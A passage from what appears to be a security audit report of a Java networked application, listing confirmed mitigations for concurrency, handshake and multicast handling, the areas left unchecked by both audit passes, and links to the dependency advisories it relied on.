  - Destructive bulk commands ask for confirmation.
  - The `permanent` flag in `ApiConnectionsAccessGenerateRequestDTO` is unused, so there are no non-expiring access keys.
- **Concurrency and resources:**
  - `LockableOperation` purges under the global write lock, and per-key locks are created only after the trust and signature checks (`HandshakeFacade.java:154`, `:235`, `:345`).
  - In-memory stores are purged or bounded. Sessions of a revoked peer are unusable, because the dispatcher requires TrustedIn and a matching `sessionId`.
  - The `ConcurrentTaskService` fail-fast path does not hang: tasks cancelled before they start are counted. The shared download `FileChannel` is closed only on cancellation, and `RetryExecutor` does not retry after it is closed.
  - `WatchdogInputStream` leaves no hanging threads, and `ThroughputMeter` keeps only 5 s of data.
  - Idle shutdown does not cut transfers: outgoing requests and response writes record activity.
  - On Java 25 (JEP 491), `synchronized` no longer pins virtual threads.
  - (second pass) See "Thread safety, shutdown and restart" above for the second pass's own pass over singletons, stores, downloads, shutdown, restart and idle tracking.
- **Handshake (second pass):**
  - The client caps responses at 8 KiB and 30 s, requires status 200 and follows no redirects.
  - The key derived from the access key uses a fast KDF. This does not matter: the key is single-use with a 10-minute TTL, and the key id already allows the same offline search (see the STRIDE table for `/s/h`).
- **Multicast (second pass):** the signature and the trust relation are checked before anything is stored, replays are rejected, and the receive buffer is 1024 bytes.

## Not covered by this audit

- **Dynamic checks.** These still need a measurement: 1.2 (how often it cascades), 2.2, 4.3 (how long a slow reader holds a permit), 4.4 (the heap effect of the window), 5.3, 6.1 and 6.2.
- **Dependencies.** The first pass did not check them; the second pass did (Area 14), except: SnakeYAML 2.6, ANTLR 4.5.1, StringTemplate 4.0.8, AspectJ weaver 1.9.25.1 and log4j-api 2.25.4 were not checked against advisories, and the seven zip4j issues reported on oss-security on 2026-12-07 were not identified. The zip4j AES parameters, unverified by the first pass, were verified by the second (see "Cryptography checks").
- **Release and Docker.** The first pass only searched for `umask` and `chmod`. The second pass read the Dockerfile, compose files and the daemon launchers' JVM options (13.1, 13.2), but not: `release/windows/*` beyond those options, the Docker CLI wrapper, and the installers in `release/portable/installer`.
- **`specs/`** was not compared with the code by either pass.
- **Read only in part:** `InetLocalAddressService`, `FileCompressionPolicyHelper`, `ExecutionProfiling`, the purge in `TunnelTrafficMonitor`, the multicast announcement sender, `LiveExecutionStrategy`, CLI utilities, and most CLI commands not named in the findings.
- **Tests.** Mostly only the method names were read.
- **Not reproduced:**
  - an `OutOfMemoryError` in a platform thread through 8.1 (it was reproduced through 9.1, see there);
  - an `OutOfMemoryError` from exactly three concurrent folder downloads (9.1); five reproduced it;
  - the tunnel path of 10.1;
  - the parallel case of 11.1;
  - the Tomcat advisories of 14.1.
- **Measurement conditions (second pass).** The 9.1 measurements used a reader on the same Windows machine. The stall over a real network, or on Linux, was not measured.
- **Platforms.** Both passes ran on Windows 11. Linux, macOS and Termux were not tested, except through the earlier Docker reproductions noted in 3.2, 3.4 and 5.1.

## Sources

The second pass's dependency findings (Area 14) rely on these advisories and release notes. The identifiers were not independently re-verified beyond this lookup.

- [Apache Tomcat 11 security advisories](https://tomcat.apache.org/security-11.html)
- [CVE-2026-59414 (Spring Boot)](https://spring.io/security/cve-2026-59414/)
- [CVE-2026-47841 (Spring Security)](https://spring.io/security/cve-2026-47841/)
- [Spring Framework 7.0.9 release notes](https://github.com/spring-projects/spring-framework/releases/tag/v7.0.9)
- [Spring Boot vulnerabilities by version](https://www.osseva.io/blog/spring-boot-vulnerabilities-by-version)
- [Spring Security vulnerabilities by version](https://www.osseva.io/blog/spring-security-vulnerabilities-by-version)
- [CVE-2026-59273 (Spring Security, SpEL injection)](https://blog.ostorlab.co/spring-security-spel-injection-rce-cve-2026-59273.html)
- [CVE-2026-142547 (jackson-core)](https://flawdb.com/CVE-2026-142547)
- [CVE-2026-68494 (jackson-core)](https://www.sentinelone.com/vulnerability-database/cve-2026-68494/)
- [Logback news](https://logback.qos.ch/news.html)
- [CVE-2026-149241 (zip4j)](https://mvnrepository.com/vulnerabilities/CVE-2026-149241)
- [oss-security post of 2026-12-07 (zip4j)](https://openwall.com/lists/oss-security/2026/12/07/2)
- [commons-lang3 advisories](https://cve.now/packages/maven/org.apache.commons:commons-lang3)
